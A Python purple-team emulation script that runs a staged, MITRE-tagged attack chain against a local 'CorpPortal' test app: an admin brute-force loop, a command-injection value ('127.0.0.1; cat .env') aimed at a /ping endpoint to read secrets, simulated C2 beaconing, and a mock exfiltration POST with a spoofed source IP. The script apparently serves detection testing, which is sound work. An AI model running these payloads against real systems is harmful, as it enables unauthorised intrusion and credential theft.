"""Multi-stage Red Team adversary emulation against CorpPortal target-app."""

import argparse
import time
import urllib.error
import urllib.parse
import urllib.request


def send_request(url: str, method: str = "GET", data: bytes | None = None, headers: dict | None = None):
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, resp.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return 0, str(e)


def run_attack_chain(base_url: str, attacker_ip: str):
    common_headers = {
        "X-Forwarded-For": attacker_ip,
        "User-Agent": "PurpleOps-RedTeam/1.0",
    }

    print(f"[*] Target: {base_url} | Simulated Attacker IP: {attacker_ip}")

    # Stage 1: Brute-Force Login (MITRE T1110)
    print("\n[Stage 1] MITRE T1110 - Brute Force Login (8 attempts)")
    for i in range(1, 9):
        payload = f'{{"username":"admin","password":"wrongpass{i}"}}'.encode()
        headers = {**common_headers, "Content-Type": "application/json"}
        status, _ = send_request(f"{base_url}/login", method="POST", data=payload, headers=headers)
        print(f"  Attempt {i}: HTTP {status}")

    # Stage 2: OS Command Injection & .env Secret Access (MITRE T1190 + T1552)
    print("\n[Stage 2] MITRE T1190 / T1552 - Command Injection & .env Secret Read")
    cmd_payload = urllib.parse.quote("127.0.0.1; cat .env")
    status, body = send_request(f"{base_url}/ping?host={cmd_payload}", headers=common_headers)
    leaked = "AWS_ACCESS_KEY_ID" in body
    print(f"  /ping exploit HTTP {status} | Secrets exposed: {leaked}")

    # Stage 3: C2 HTTP Beaconing (MITRE T1071)
    print("\n[Stage 3] MITRE T1071 - C2 HTTP Beaconing (5 callbacks)")
    for i in range(1, 6):
        headers = {**common_headers, "X-Agent-ID": "purple-implant-01"}
        status, _ = send_request(f"{base_url}/beacon", headers=headers)
        print(f"  Beacon {i}/5: HTTP {status}")
        time.sleep(0.5)

    # Stage 4: Data Exfiltration (MITRE T1041)
    print("\n[Stage 4] MITRE T1041 - Simulated Data Exfiltration")
    exfil_data = b"EXFIL_BUNDLE|AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE|DB_PASSWORD=SuperSecretProdDB@2026"
    status, body = send_request(f"{base_url}/exfil", method="POST", data=exfil_data, headers=common_headers)
    print(f"  /exfil HTTP {status} | Response: {body.strip()}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="PurpleOps Multi-Stage Attack Chain")
    parser.add_argument("--target", default="http://localhost:5000", help="Target app base URL")
    parser.add_argument("--attacker-ip", default="185.220.101.42", help="Simulated attacker source IP")
    args = parser.parse_args()
    run_attack_chain(args.target, args.attacker_ip)
